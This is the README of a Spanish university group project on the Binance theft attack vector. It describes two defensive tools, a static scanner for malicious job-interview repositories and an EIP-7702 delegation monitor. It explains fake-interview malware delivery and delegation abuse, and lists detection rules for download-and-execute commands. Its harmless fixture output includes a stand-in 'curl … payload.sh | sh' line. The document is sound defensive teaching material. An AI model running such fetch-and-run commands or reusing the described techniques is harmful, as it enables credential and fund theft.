# Vectores de ataque · Anexo práctico: robo a Binance (octubre de 2026)

Repositorio de apoyo para la **Actividad grupal "Vectores de ataque"** (UNIR, Grado en Ingeniería
Informática). Contiene dos herramientas **defensivas**, documentadas y probadas, que cubren las dos
fases del vector de ataque del robo a Binance:

| Fase del ataque | Qué hicieron los atacantes | Herramienta de este repo | Qué aporta |
|---|---|---|---|
| **1. Acceso inicial** | Entrevista de trabajo falsa: la "prueba técnica" ejecutaba malware al instalarla o abrirla. | [`repo-checker/`](repo-checker/) | Analiza el repositorio **antes** de abrirlo o instalarlo y señala todos los puntos de ejecución automática y el código ofuscado. |
| **2. Robo de fondos** | Abuso de **EIP-7702**: la EOA de una hot wallet pasó a delegar su código en un contrato controlado por el atacante. | [`delegation-monitor/`](delegation-monitor/) | Vigila tus EOA con `eth_getCode` y alerta en cuanto aparece un designador de delegación `0xef0100…`, indicando a qué contrato apunta. Incluye una demo local con Anvil. |

**Autores** (grupo de la actividad, UNIR):

* Jesus David Rojas Ordoñez
* Rafael Orozco Almario
* Alejandro Rivero Ballesteros
* Gorka José Brocal de Arriba

> **Alcance ético.** Nada de este repositorio ataca sistemas reales: no hay malware, ni contratos que
> muevan fondos, ni claves de mainnet. Los "repos maliciosos" de ejemplo solo hacen `echo`, el
> contrato de la demo es un contador y la demo se niega a funcionar fuera de una cadena local.

Relación con la rúbrica de la actividad:

* **Información recopilada (40 %)** y **explicación detallada del ataque (40 %)**: la sección
  [El vector de ataque](#el-vector-de-ataque) resume el mecanismo técnico; las herramientas y la demo
  lo reproducen de forma controlada (el vídeo se graba siguiendo [`DEMO.md`](DEMO.md)).
* **Recomendaciones para evitar el ataque (20 %)**: sección [Recomendaciones](#recomendaciones) y las
  propias herramientas como controles concretos.

---

## Índice

1. [El vector de ataque](#el-vector-de-ataque)
2. [Instalación](#instalación)
3. [repo-checker](#repo-checker)
4. [delegation-monitor](#delegation-monitor)
5. [Tests](#tests)
6. [Recomendaciones](#recomendaciones)
7. [Limitaciones](#limitaciones)
8. [Estructura del repositorio](#estructura-del-repositorio)
9. [Vídeo de la demo](#vídeo-de-la-demo)
10. [Uso de inteligencia artificial](#uso-de-inteligencia-artificial)

---

## El vector de ataque

### Atribución y contexto

El robo (unos **6.340 M$**, octubre de 2026) se atribuye a **TraderTraitor**, subgrupo norcoreano
vinculado a Lazarus y especializado en empresas de criptomonedas. Su técnica de acceso inicial más
característica es la **ingeniería social a empleados técnicos** mediante falsas ofertas de trabajo,
familia de campañas documentada públicamente como *Contagious Interview* / *Operation Dream Job*.

> Los datos concretos del caso (cifras, cronología, comunicados) deben citarse con las fuentes
> recopiladas por el grupo en la memoria. Este README describe el **mecanismo técnico**, que es lo que
> reproducen las herramientas.

### Fase 1 · Acceso inicial: la "prueba técnica"

1. Un falso reclutador contacta a un empleado (LinkedIn, Telegram…) con una oferta atractiva.
2. Tras una o dos entrevistas, envía una **prueba técnica**: un repositorio (GitHub/GitLab/Bitbucket
   o un `.zip`) con un proyecto aparentemente normal (un DEX, un panel de trading…).
3. El candidato sigue las instrucciones habituales: abrir el proyecto en el IDE, `npm install`,
   `npm start`, `pip install -e .`, `make`… **Cualquiera de esos pasos ejecuta código del atacante**:

   | Punto de ejecución automática | Cuándo se dispara |
   |---|---|
   | `preinstall` / `install` / `postinstall` / `prepare` en `package.json` | `npm install` |
   | `.vscode/tasks.json` con `"runOptions": {"runOn": "folderOpen"}` | Al abrir la carpeta en VS Code (si se confía en ella) |
   | `.devcontainer/devcontainer.json` → `initializeCommand` | Al abrir en contenedor (se ejecuta en el host) |
   | `setup.py` con `cmdclass`, backend local en `pyproject.toml` | `pip install .` |
   | Git hooks (`.git/hooks`, `.husky`, `core.hooksPath`, `fsmonitor`) | `git commit`, `git checkout`, `git status`… |
   | `Makefile` | `make`, `make install` |
   | Código ofuscado en ficheros que se cargan al arrancar | `npm start`, `python main.py` |

4. La carga útil suele ser un *loader* ofuscado (base64, `eval`, `new Function`, código escondido
   tras cientos de espacios) que descarga un infostealer/backdoor: roba credenciales, cookies de
   sesión, datos de extensiones de carteras y da acceso remoto al equipo del empleado.
5. Desde el equipo comprometido los atacantes pivotan hacia la infraestructura que firma
   transacciones de la hot wallet.

### Fase 2 · Robo de fondos: abuso de EIP-7702

**EIP-7702** (activado en Ethereum con la actualización *Pectra*, 2025) añade la transacción de
**tipo 4 (set-code)**. Con ella una cuenta EOA firma una *autorización* `(chainId, dirección, nonce)`
y, a partir de ese momento, su código pasa a ser un **designador de delegación**:

```
eth_getCode(EOA) = 0xef0100 || <dirección de 20 bytes del contrato delegado>     (23 bytes)
```

Toda llamada a la EOA ejecuta el código del contrato delegado **con la identidad, el saldo y el
almacenamiento de la EOA**. Propiedades que la hacen atractiva para un atacante:

* La autorización la puede **firmar** quien tenga la clave (o engañe al firmante) y la puede
  **enviar** cualquier otra cuenta, que paga el gas (en la demo, el "patrocinador").
* Si el contrato delegado tiene funciones sin control de acceso (p. ej. un *sweeper*), cualquiera
  puede vaciar ETH y tokens en lote, en una sola transacción.
* La delegación **persiste** hasta que se revoca explícitamente (delegando en `0x000…000`); y el
  almacenamiento escrito mientras estuvo delegada **no se borra** (la demo lo muestra).
* Una autorización firmada con `chainId = 0` es válida en todas las cadenas EVM con EIP-7702.

Una EOA de hot wallet **nunca** debería tener código. Por eso basta con vigilar `eth_getCode` de
tus propias direcciones: si aparece `0xef0100…` sin que lo hayas autorizado tú, es un incidente.

---

## Instalación

Requisitos: **Python 3.10+** (probado con 3.13.3 en Windows 11). Para la demo, además
**Foundry/Anvil** (probado con anvil 1.10.1).

```bash
# 1) Entorno virtual
python -m venv .venv
# Windows (PowerShell):  .venv\Scripts\Activate.ps1
# Linux/macOS:           source .venv/bin/activate

# 2) Dependencias (repo-checker no necesita ninguna; web3 es para delegation-monitor)
pip install -r requirements-dev.txt      # web3 + pytest
```

**Foundry (Anvil)**

* Linux/macOS: sigue https://getfoundry.sh (`foundryup`). Fíjate en que el instalador oficial se
  ejecuta con `curl … | bash`: exactamente el patrón que `repo-checker` marca como **alto**. Es un
  buen ejemplo de que el riesgo depende de **en quién confías**, no solo del comando.
* Windows: descarga `foundry_vX.Y.Z_win32_amd64.zip` de
  https://github.com/foundry-rs/foundry/releases, **comprueba el SHA-256** con el fichero `.sha256`
  publicado y descomprime `anvil.exe` en `%USERPROFILE%\.foundry\bin` (la demo lo busca ahí si no
  está en el `PATH`).

```bash
anvil --version     # anvil Version: 1.10.1
```

---

## repo-checker

`repo-checker/repo_checker.py` — Python 3, **solo biblioteca estándar**, **no ejecuta nada** del
repositorio analizado (lee bytes del disco, no sigue enlaces simbólicos; hay un test que lo verifica
interceptando `subprocess` y `os.system`).

### Uso

```bash
python repo-checker/repo_checker.py RUTA_DEL_REPO                       # informe en consola
python repo-checker/repo_checker.py RUTA_DEL_REPO --json informe.json   # + informe JSON
python repo-checker/repo_checker.py RUTA_DEL_REPO --formato json        # JSON por la salida estándar
```

Código de salida: `0` riesgo bajo · `1` medio · `2` alto · `3` error. Sirve para usarlo en scripts:
`python repo_checker.py prueba/ || echo "¡No lo abras!"`.

Flujo recomendado al recibir una prueba técnica:

```bash
git clone --no-checkout https://…/prueba.git && cd prueba && git checkout   # sin abrir el IDE
python ../repo-checker/repo_checker.py .
```

### Qué detecta

| Regla | Nivel | Qué busca |
|---|---|---|
| `NPM-LIFECYCLE` | medio / **alto** si el comando descarga, decodifica o usa `node -e` | `preinstall`, `install`, `postinstall`, `prepublish`, `preprepare`, `prepare`, `postprepare` |
| `NPM-SCRIPT-PELIGROSO` | alto en `start`/`dev`/`test`…, medio en el resto | `curl\|sh`, `node -e`, base64… en cualquier script |
| `NPM-DEP-EXTERNA` | medio | Dependencias desde `github:`, `git+`, `http(s):`, `file:` |
| `VSCODE-FOLDEROPEN` | **alto** | Tareas con `"runOn": "folderOpen"` (admite JSONC: comentarios y comas finales) |
| `VSCODE-AUTOTASKS` / `VSCODE-SETTINGS-EJECUTABLE` | alto / medio | `task.allowAutomaticTasks: on`; cambio de shell/intérprete/git en `settings.json` |
| `DEVCONTAINER-CMD` | **alto** (`initializeCommand`) / medio | Comandos automáticos de devcontainer |
| `GIT-HOOK` | **alto** en `.git/hooks`, medio en `.husky`/`.githooks` | Hooks de git distribuidos con el repo |
| `GIT-CONFIG` | **alto** | `.git/config` con `hooksPath`, `fsmonitor`, `sshCommand`, `editor`, `pager`, filtros |
| `PY-SETUP` | bajo / medio / **alto** | `setup.py` con `cmdclass`, procesos, red, `exec`, base64 |
| `PY-BACKEND-LOCAL`, `PY-CMDCLASS`, `PY-BACKEND-RARO`, `PY-PTH` | alto / medio | `pyproject.toml` con backend en el repo, ficheros `.pth` con `import` |
| `MAKEFILE-PELIGROSO` / `MAKEFILE` | alto / bajo | Recetas que descargan y ejecutan; o simplemente presencia de Makefile |
| `BASE64-LARGO` | medio / **alto** si el fichero también usa `eval`/`Function`/procesos | Cadenas base64 de ≥ 200 caracteres |
| `JS-EVAL`, `JS-FUNCTION`, `JS-CHILD-PROCESS`, `JS-DECODE-EXEC` | medio / alto | `eval`, `new Function`, `child_process`, `eval(atob(…))` |
| `PY-EXEC`, `PY-PROCESOS`, `PY-DECODE-EXEC` | medio / alto | `exec`/`eval`, `subprocess`, `exec(base64.b64decode(…))` |
| `DESCARGA-Y-EJECUTA` | **alto** | `curl\|sh`, `wget\|bash`, `iwr\|iex`, `powershell -enc`, `certutil -urlcache`, `mshta` |
| `CODIGO-OCULTO-ESPACIOS` | **alto** | Código tras ≥ 150 espacios en la misma línea (fuera de la vista del editor) |
| `RUTAS-CARTERAS` | **alto** | IDs de extensiones (MetaMask, Phantom…), `Login Data`, `wallet.dat`, Solana `id.json`… |
| `URL-IP-PUERTO`, `HEX-ESCAPES`, `LINEA-MUY-LARGA` | medio | URL con IP:puerto (C2), `\xNN` masivos, líneas > 1000 caracteres |
| `NODE-MODULES-INCLUIDO`, `SYMLINK-EXTERNO`, `FICHERO-GRANDE` | medio / bajo | `node_modules` versionado, enlaces fuera del repo, ficheros > 2 MiB |

El **riesgo global** es el nivel más alto entre los hallazgos.

### Fixtures de ejemplo (inofensivas)

En `repo-checker/tests/fixtures/` hay tres repos de prueba. Todo lo que "haría algo" solo imprime
texto; las IP son del rango de documentación `203.0.113.0/24` (RFC 5737) y los dominios `.invalid`
(RFC 2606).

| Fixture | Imita | Riesgo esperado | Resultado |
|---|---|---|---|
| `repo_limpio` | Prueba técnica legítima | bajo | **bajo**, 0 hallazgos |
| `repo_npm_postinstall` | DEX en Node con `postinstall`, loader base64, código tras espacios, IP:1224 | alto | **alto**, 10 hallazgos (4 altos) |
| `repo_python_vscode` | Proyecto Python con `folderOpen`, `setup.py` con `cmdclass`, husky, devcontainer, Makefile | alto | **alto**, 7 hallazgos (4 altos) |

### Capturas de la salida

`python repo-checker/repo_checker.py repo-checker/tests/fixtures/repo_npm_postinstall`

```text
========================================================================
 repo-checker 1.0.0 · análisis estático (no se ha ejecutado nada)
========================================================================
 Repositorio : .\repo-checker\tests\fixtures\repo_npm_postinstall
 Ficheros    : 5
 Hallazgos   : 10  (alto=4, medio=6, bajo=0)
 RIESGO      : ALTO
------------------------------------------------------------------------
 [ALTO ] NPM-LIFECYCLE  package.json:9
         motivo   : Script 'prepare' de ciclo de vida: npm lo ejecuta AUTOMÁTICAMENTE al hacer `npm install`, sin preguntar. Además, descarga y ejecuta código de Internet (curl|sh o equivalente). Instala con `npm install --ignore-scripts` hasta revisarlo.
         evidencia: "prepare": "echo fixture: curl https://example.invalid/payload.sh | sh"
 [ALTO ] BASE64-LARGO  scripts/setup.js:6
         motivo   : Cadena tipo base64 de 308 caracteres en un fichero que además ejecuta código dinámico o procesos: patrón de carga útil oculta.
         evidencia: RklYVFVSRSBJTk9GRU5TSVZBIERFIFJFUE8tQ0hFQ0tFUi4gRXN0ZSB0ZXh0…
 [ALTO ] CODIGO-OCULTO-ESPACIOS  server/config.js:3
         motivo   : Código precedido de cientos de espacios en la misma línea: truco para que quede fuera de la vista en el editor o en la web de GitHub.
         evidencia: console.log('fixture: codigo oculto tras espacios (inofensivo)'); // Identificado
 [ALTO ] RUTAS-CARTERAS  server/config.js:4
         motivo   : Referencias a datos de carteras de criptomonedas, extensiones de navegador o contraseñas guardadas: comportamiento típico de infostealer (BeaverTail/InvisibleFerret en campañas de entrevistas falsas).
         evidencia: // Identificador de la extensión MetaMask, solo como texto de ejemplo: nkbihfbeogaeaoehlefnkodbefgpgknn
 [MEDIO] NPM-LIFECYCLE  package.json:7
         motivo   : Script 'preinstall' de ciclo de vida: npm lo ejecuta AUTOMÁTICAMENTE al hacer `npm install`, sin preguntar. Instala con `npm install --ignore-scripts` hasta revisarlo.
         evidencia: "preinstall": "echo fixture: preinstall inofensivo"
 [MEDIO] NPM-LIFECYCLE  package.json:8
         motivo   : Script 'postinstall' de ciclo de vida: npm lo ejecuta AUTOMÁTICAMENTE al hacer `npm install`, sin preguntar. Instala con `npm install --ignore-scripts` hasta revisarlo.
         evidencia: "postinstall": "node scripts/setup.js"
 [MEDIO] NPM-DEP-EXTERNA  package.json:13
         motivo   : La dependencia 'chart-utils' no se descarga del registro de npm sino de una URL/repositorio/ruta: escapa a las comprobaciones habituales y sus scripts de instalación también se ejecutan.
         evidencia: "chart-utils": "github:ejemplo-invalido/chart-utils"
 [MEDIO] JS-CHILD-PROCESS (x3)  scripts/setup.js:3
         motivo   : Uso de child_process: el código JavaScript lanza procesos del sistema operativo.
         evidencia: const { execSync } = require('child_process');
 [MEDIO] JS-FUNCTION  scripts/setup.js:12
         motivo   : Constructor Function(...): equivalente a eval, muy usado para ocultar código.
         evidencia: const saludo = new Function("return 'fixture inofensiva'");
 [MEDIO] URL-IP-PUERTO  server/config.js:2
         motivo   : URL con IP y puerto en lugar de dominio: habitual en servidores de mando y control (C2).
         evidencia: // Servidor de ejemplo (rango de documentación RFC 5737): http://203.0.113.10:1224/api
------------------------------------------------------------------------
 Recomendación: NO abras el repo en modo de confianza ni ejecutes install/start/make.
 Si debes probarlo, usa una máquina virtual desechable sin carteras ni credenciales.
```

`python repo-checker/repo_checker.py repo-checker/tests/fixtures/repo_python_vscode`

```text
 RIESGO      : ALTO
------------------------------------------------------------------------
 [ALTO ] DEVCONTAINER-CMD  .devcontainer/devcontainer.json:5
         motivo   : devcontainer define 'initializeCommand', que se lanza automáticamente al abrir el proyecto en un contenedor. initializeCommand se ejecuta en TU MÁQUINA (no en el contenedor).
 [ALTO ] VSCODE-FOLDEROPEN  .vscode/tasks.json:8
         motivo   : Tarea de VS Code con "runOn": "folderOpen": se ejecuta SOLA al abrir la carpeta si el espacio de trabajo es de confianza. Abre el repo en Modo restringido (no confiar) hasta revisarlo.
         evidencia: preparar-entorno: echo fixture: tarea folderOpen inofensiva
 [ALTO ] MAKEFILE-PELIGROSO  Makefile:5
 [ALTO ] PY-SETUP  setup.py
         motivo   : setup.py se ejecuta como programa Python durante `pip install .` y en este caso redefine comandos de instalación (cmdclass), lanza procesos. …
 [MEDIO] DEVCONTAINER-CMD  .devcontainer/devcontainer.json:6
 [MEDIO] GIT-HOOK  .husky/pre-commit
 [MEDIO] PY-PROCESOS  setup.py:12
```
(extracto; salida completa en [`docs/capturas/`](docs/capturas/))

Fragmento del informe JSON (`--json informe.json`):

```json
{
  "repositorio": "repo-checker\\tests\\fixtures\\repo_python_vscode",
  "version": "1.0.0",
  "riesgo": "alto",
  "resumen": { "bajo": 0, "medio": 3, "alto": 4 },
  "archivos_analizados": 8,
  "hallazgos": [
    {
      "regla": "VSCODE-FOLDEROPEN",
      "nivel": "alto",
      "archivo": ".vscode/tasks.json",
      "linea": 8,
      "motivo": "Tarea de VS Code con \"runOn\": \"folderOpen\": se ejecuta SOLA al abrir la carpeta si el espacio de trabajo es de confianza. …",
      "evidencia": "preparar-entorno: echo fixture: tarea folderOpen inofensiva",
      "ocurrencias": 1
    }
  ]
}
```

---

## delegation-monitor

* `delegation-monitor/monitor.py` — monitor de **solo lectura**: no usa ni acepta claves privadas,
  no envía transacciones. Configurable por RPC (`--rpc` o variable `RPC_URL`).
* `delegation-monitor/demo_anvil.py` — demo en cadena local. Solo usa las cuentas de prueba públicas
  de Anvil y **aborta** si el RPC no es `localhost` o si el `chain_id` no es 31337.
* `delegation-monitor/contracts/Counter.sol` — contrato inocuo (`increment()` y `number()`, sin
  funciones `payable` ni llamadas externas). `Counter.json` guarda el bytecode compilado con
  `solc 0.8.28` para que la demo no necesite compilar.

### Uso del monitor

```bash
cd delegation-monitor

# Direcciones sueltas
python monitor.py --rpc http://127.0.0.1:8545 0x70997970C51812dc3A010C7d01b50e0d17dc79C8

# Desde fichero (una por línea, etiqueta opcional) y vigilancia continua
python monitor.py --direcciones direcciones.ejemplo.txt --vigilar 2

# Salida JSON y contratos de delegación autorizados (no generan alerta)
python monitor.py --direcciones mis_hot_wallets.txt --permitidos 0xContratoAuditado --json

# Contra una red real: solo hace lecturas (eth_getCode, eth_blockNumber)
RPC_URL=https://TU-NODO python monitor.py --direcciones mis_hot_wallets.txt --vigilar 12
```

Códigos de salida: `0` sin delegaciones no autorizadas · `2` alerta · `3` error (RPC inaccesible,
dirección mal formada…). En modo `--vigilar` revisa **cada bloque nuevo** (no solo el último), para
no perder una delegación que se pone y se quita en pocos bloques (delegar → vaciar → revocar).

Para cada dirección informa del tipo (`eoa`, `eoa_delegada`, `contrato`), el código devuelto, el
contrato delegado, si este tiene código (y cuántos bytes) y si está en la lista de permitidos.

### Demo con Anvil

```bash
python delegation-monitor/demo_anvil.py            # arranca su propio anvil y lo para al final
python delegation-monitor/demo_anvil.py --pausa    # espera ENTER entre pasos (para el vídeo)
python delegation-monitor/demo_anvil.py --rpc http://127.0.0.1:8545   # usa un anvil ya arrancado
```

Pasos: despliega `Counter` → el monitor ve la hot wallet limpia → la hot wallet firma una
autorización EIP-7702 hacia `Counter` y otra cuenta la envía en una transacción tipo 4 que además
llama a `increment()` → el monitor da **ALERTA** con el destino → se revoca delegando en
`0x000…000` → el monitor vuelve a **OK**. Para la grabación del vídeo, ver [`DEMO.md`](DEMO.md).

### Capturas de la salida

`python delegation-monitor/demo_anvil.py` (extracto; completa en
[`docs/capturas/demo_anvil.txt`](docs/capturas/demo_anvil.txt)):

```text
════════════════════════════════════════════════════════════════════════
 PASO 3. El monitor revisa las cuentas ANTES de la delegación
════════════════════════════════════════════════════════════════════════
[OK    ] 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 (hot-wallet (víctima))
          tipo=eoa  código=0x
          EOA sin código: sin delegación EIP-7702.

════════════════════════════════════════════════════════════════════════
 PASO 4. Delegación EIP-7702 de la hot wallet hacia Counter
════════════════════════════════════════════════════════════════════════
   Transacción tipo 4 minada en el bloque 2
   eth_getCode(hot wallet) = 0xef01005fbdb2315678afecb367f032d93f642f64180aa3
                             └ef0100┘└──────── dirección de Counter ────────┘
   number en el almacenamiento de la HOT WALLET = 1; en el propio contrato Counter = 0
   => el código delegado actúa con la identidad y el almacenamiento de la EOA.

════════════════════════════════════════════════════════════════════════
 PASO 5. El monitor revisa las cuentas DESPUÉS de la delegación
════════════════════════════════════════════════════════════════════════
[ALERTA] 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 (hot-wallet (víctima))
          tipo=eoa_delegada  código=0xef01005fbdb2315678afecb367f032d93f642f64180aa3
          delegado en -> 0x5fbdb2315678afecb367f032d93f642f64180aa3  (contrato con 405 bytes de código)
          ¡ALERTA! La EOA tiene código de delegación EIP-7702 hacia 0x5fbdb2315678afecb367f032d93f642f64180aa3. Cualquiera que llame a esta cuenta ejecuta ese contrato con su saldo y permisos.

════════════════════════════════════════════════════════════════════════
 PASO 6. Revocación: delegar en la dirección cero
════════════════════════════════════════════════════════════════════════
   eth_getCode(hot wallet) = 0x  (vacío otra vez)
   Nota: el almacenamiento escrito mientras estaba delegada NO se borra (slot 0 = 1).
[OK    ] 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 (hot-wallet (víctima))
          tipo=eoa  código=0x
          EOA sin código: sin delegación EIP-7702.
```

Monitor en vigilancia en otra terminal mientras corre la demo
([`docs/capturas/monitor_vigilar.txt`](docs/capturas/monitor_vigilar.txt)):

```text
[12:28:39] Vigilando 2 dirección(es) bloque a bloque, sondeo cada 0.5 s… (Ctrl+C para salir)

[12:28:43] CAMBIO en el bloque 2:
[ALERTA] 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 (hot-wallet)
          tipo=eoa_delegada  código=0xef01005fbdb2315678afecb367f032d93f642f64180aa3
          delegado en -> 0x5fbdb2315678afecb367f032d93f642f64180aa3  (contrato con 405 bytes de código)
          ¡ALERTA! La EOA tiene código de delegación EIP-7702 hacia 0x5fbdb2315678afecb367f032d93f642f64180aa3. …

[12:28:43] CAMBIO en el bloque 3:
[OK    ] 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 (hot-wallet)
          tipo=eoa  código=0x
          EOA sin código: sin delegación EIP-7702.
```

---

## Tests

```bash
python -m pytest            # desde la raíz del repositorio
```

Resultado obtenido (Windows 11, Python 3.13.3, web3 8.0.0, pytest 9.2.0, anvil 1.10.1):

```text
52 passed in 5.28s
```

* `repo-checker/tests/test_repo_checker.py` (27 tests): las tres fixtures, reglas sueltas sobre
  carpetas temporales (incluidos `.git/hooks` y `.git/config` con `fsmonitor`), CLI, JSON, códigos de
  salida y un test que garantiza que el análisis **no lanza procesos**.
* `delegation-monitor/tests/test_monitor.py` (25 tests): detección del designador (longitudes y
  prefijos incorrectos), permitidos, formato de ficheros, salvaguardas de la demo y dos tests de
  **integración con Anvil** (demo completa y códigos de salida del CLI). Si Anvil no está instalado,
  estos dos se omiten (`skipped`) en lugar de fallar.

---

## Recomendaciones

**Para personas (fase 1, acceso inicial)**

1. Desconfía de procesos de selección que te piden ejecutar código antes de firmar nada, sobre todo
   con urgencia o con un salario por encima de mercado. Verifica al reclutador por un canal oficial
   de la empresa.
2. Pasa `repo-checker` **antes** de abrir el repositorio. Ábrelo en VS Code en **Modo restringido**
   (no confíes en la carpeta) y no aceptes la recomendación de extensiones.
3. Instala con `npm install --ignore-scripts` / `pip download` y revisa antes de ejecutar.
4. Ejecuta las pruebas técnicas en una **máquina virtual o contenedor desechable**, sin carteras,
   sin sesiones de trabajo abiertas, sin claves SSH ni credenciales de la empresa.

**Para la organización**

5. Separa el equipo de uso personal/candidaturas del equipo con acceso a producción; prohíbe en la
   política ejecutar código de terceros en equipos privilegiados.
6. EDR y reglas de detección para procesos hijos de `node`, `python`, `code` que hagan conexiones
   salientes a IP:puerto o lean perfiles de navegador/extensiones de carteras.
7. Formación específica sobre las campañas de entrevistas falsas dirigidas al sector cripto.

**Para la custodia de fondos (fase 2, EIP-7702)**

8. Las claves de hot wallet nunca deben estar en equipos de empleados: **HSM o MPC** con
   **motor de políticas** que **rechace firmar autorizaciones EIP-7702** y transacciones tipo 4 salvo
   en flujos aprobados explícitamente.
9. Vigila tus EOA con `delegation-monitor --vigilar` (o equivalente en tu SIEM) y trata cualquier
   `0xef0100…` no autorizado como incidente crítico: pausa retiradas y rota a direcciones nuevas.
10. Limita el saldo de las hot wallets al mínimo operativo y mueve el resto a cold storage con
    multifirma; establece límites de retirada por ventana temporal.
11. Si usas delegaciones legítimas (smart accounts), mantén una lista de contratos **auditados**
    permitidos (`--permitidos`) y rechaza autorizaciones con `chainId = 0`.

---

## Limitaciones

**repo-checker**

* Es **heurístico** (expresiones regulares y reglas): un atacante que conozca las reglas puede
  evitarlas (ofuscación sin base64, carga útil descargada en tiempo de ejecución, binarios
  precompilados, código en otros lenguajes como Go, Rust o Java, imágenes Docker…).
* Produce **falsos positivos**: muchos proyectos legítimos usan `postinstall` (esbuild, prisma),
  `prepare` con husky o `child_process`. El informe explica el motivo para que decida una persona.
* No analiza `node_modules` ni las dependencias que se descargarían (se puede combinar con
  `npm audit`, Socket, OSV…), ni la reputación del autor o del repositorio.
* No sustituye a ejecutar la prueba en una máquina virtual aislada.

**delegation-monitor**

* **Detecta, no previene**: si la delegación y el vaciado ocurren en la misma transacción o bloque,
  la alerta llega después. Su valor está en reducir el tiempo de respuesta, detectar delegaciones
  "durmientes" y servir de control de auditoría. La prevención real está en la firma (HSM/MPC con
  políticas).
* Solo vigila las direcciones de la lista y depende de un RPC de confianza; la revisión bloque a
  bloque necesita que el nodo conserve el estado de los bloques recientes (los nodos *full* guardan
  unos 128; para rangos mayores hace falta un nodo *archive*). Por diseño revisa como máximo 200
  bloques pendientes por sondeo.
* No analiza el **código** del contrato delegado (solo indica si existe y su tamaño); clasificarlo
  como malicioso requeriría análisis adicional.
* No gestiona reorganizaciones de cadena más allá de reiniciar el seguimiento si el número de
  bloque retrocede.
* Probado contra Anvil; la detección se basa solo en `eth_getCode`, por lo que funciona con
  cualquier cliente EVM que implemente EIP-7702, pero no se ha probado contra mainnet.

---

## Estructura del repositorio

```text
.
├── README.md                    ← este documento
├── DEMO.md                      ← guion para grabar el vídeo
├── demo_vectores_binance.mp4    ← vídeo de la demo (≈ 4 min 30 s)
├── Actividad2_Grupal_Vectores_de_ataque.docx ← memoria de la actividad
├── pytest.ini · requirements-dev.txt · .gitignore
├── docs/capturas/               ← salidas reales (txt y json) usadas en este README
├── repo-checker/
│   ├── repo_checker.py
│   └── tests/
│       ├── test_repo_checker.py
│       └── fixtures/            ← 3 repos de ejemplo INOFENSIVOS
│           ├── repo_limpio/
│           ├── repo_npm_postinstall/
│           └── repo_python_vscode/
└── delegation-monitor/
    ├── monitor.py
    ├── demo_anvil.py
    ├── requirements.txt
    ├── direcciones.ejemplo.txt
    ├── contracts/Counter.sol · Counter.json
    └── tests/test_monitor.py
```

> Nota: si pasas `repo-checker` sobre **este** repositorio dará riesgo alto, porque las fixtures y el
> propio código del analizador contienen a propósito los patrones que busca.

---

## Vídeo de la demo

[`demo_vectores_binance.mp4`](demo_vectores_binance.mp4) (≈ 4 min 30 s) recorre el guion de
[DEMO.md](DEMO.md): `repo-checker` sobre los tres repositorios de ejemplo y `delegation-monitor` con
Anvil, con la alerta en el bloque 2 y la vuelta a OK en el bloque 3. Las salidas que aparecen son las
de una ejecución real de las herramientas (9 de diciembre de 2026); la narración es una voz sintética.

## Uso de inteligencia artificial

Este trabajo se ha elaborado con ayuda de **Claude** (Anthropic), mediante **Claude Code**. Se ha
usado para:

* Investigar y contrastar fuentes sobre el caso y redactar partes de la memoria.
* Generar el vídeo de la demo a partir de la ejecución real de las herramientas.
* Publicar el repositorio en GitHub.

El contenido final es responsabilidad del grupo. Los commits en
los que ha participado Claude lo indican con la línea `Co-Authored-By`.
